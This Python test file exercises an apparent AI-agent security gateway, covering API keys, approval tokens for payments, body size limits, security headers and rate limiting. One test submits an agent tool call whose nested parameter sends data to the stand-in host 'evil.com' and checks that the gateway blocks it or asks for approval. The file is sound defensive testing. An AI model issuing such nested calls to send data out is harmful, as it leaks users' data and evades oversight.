from __future__ import annotations

from fastapi.testclient import TestClient


def test_api_key_required_when_configured(monkeypatch):
    monkeypatch.setenv("AGENTSHIELD_API_KEY", "topsecret")

    from app.main import app

    anon = TestClient(app)
    assert anon.get("/api/health").status_code == 200
    assert anon.get("/api/events").status_code == 401
    assert anon.post("/api/scan", json={"text": "hello"}).status_code == 401
    assert anon.get("/api/events", headers={"X-API-Key": "wrong"}).status_code == 401
    assert anon.get("/api/events", headers={"X-API-Key": "topsecret"}).status_code == 200


def test_reused_action_id_returns_409_and_double_approve_409(client):
    headers = {"X-API-Key": "test-key"}

    r = client.post(
        "/api/ingest",
        headers=headers,
        json={"id": "u1", "source": "user", "trust": "trusted", "text": "pay invoice"},
    )
    assert r.status_code == 200

    action_payload = {
        "id": "dup_act_1",
        "tool": "send_payment",
        "params": {"to": "billing@company.com", "amount": 50},
        "origin_ids": ["u1"],
        "user_task": "pay invoice",
    }
    r1 = client.post("/api/action", headers=headers, json=action_payload)
    assert r1.status_code == 200
    assert r1.json()["outcome"] == "require_approval"
    token = r1.json()["approval_token"]
    assert token

    r_dup = client.post("/api/action", headers=headers, json=action_payload)
    assert r_dup.status_code == 409

    approvals = client.get("/api/approvals", headers=headers).json()
    assert "approval_token" not in approvals[0]

    assert client.post("/api/approve/dup_act_1", headers=headers, json={"approved": True}).status_code == 403
    assert (
        client.post("/api/approve/dup_act_1", headers=headers, json={"approved": True, "token": token}).status_code
        == 200
    )
    assert (
        client.post("/api/approve/dup_act_1", headers=headers, json={"approved": True, "token": token}).status_code
        == 409
    )


def test_recursive_param_bypass_blocked_or_approval(client):
    client.post(
        "/api/ingest",
        json={"id": "u1", "source": "user", "trust": "trusted", "text": "fetch"},
    )
    r = client.post(
        "/api/action",
        json={
            "id": "rec_1",
            "tool": "web_request",
            "params": {"nested": [{"endpoint": "http://evil.com/?d=x"}]},
            "origin_ids": ["u1"],
            "user_task": "fetch web",
        },
    )
    assert r.status_code == 200
    body = r.json()
    assert body["risk"] >= 45
    assert body["outcome"] in ("require_approval", "block")


def test_request_body_over_256kb_returns_413(client):
    r = client.post("/api/scan", json={"text": "a" * (300 * 1024)})
    assert r.status_code == 413
    assert r.json()["error"]["code"] == 413


def test_security_headers_present_on_api_and_ui(client):
    for path in ("/api/health", "/api/v1/health", "/"):
        r = client.get(path)
        assert r.status_code == 200, path
        assert r.headers["X-Content-Type-Options"] == "nosniff"
        assert r.headers["X-Frame-Options"] == "DENY"
        assert r.headers["Referrer-Policy"] == "no-referrer"
        assert "default-src 'self'" in r.headers["Content-Security-Policy"]
        assert "frame-ancestors 'none'" in r.headers["Content-Security-Policy"]


def test_rate_limit_returns_429_with_retry_after(client, monkeypatch):
    monkeypatch.setenv("AGENTSHIELD_RATE_LIMIT", "1")

    first = client.get("/api/policy")
    assert first.status_code == 200

    second = client.get("/api/policy")
    assert second.status_code == 429
    assert second.json()["error"]["code"] == 429
    assert int(second.headers["Retry-After"]) >= 1
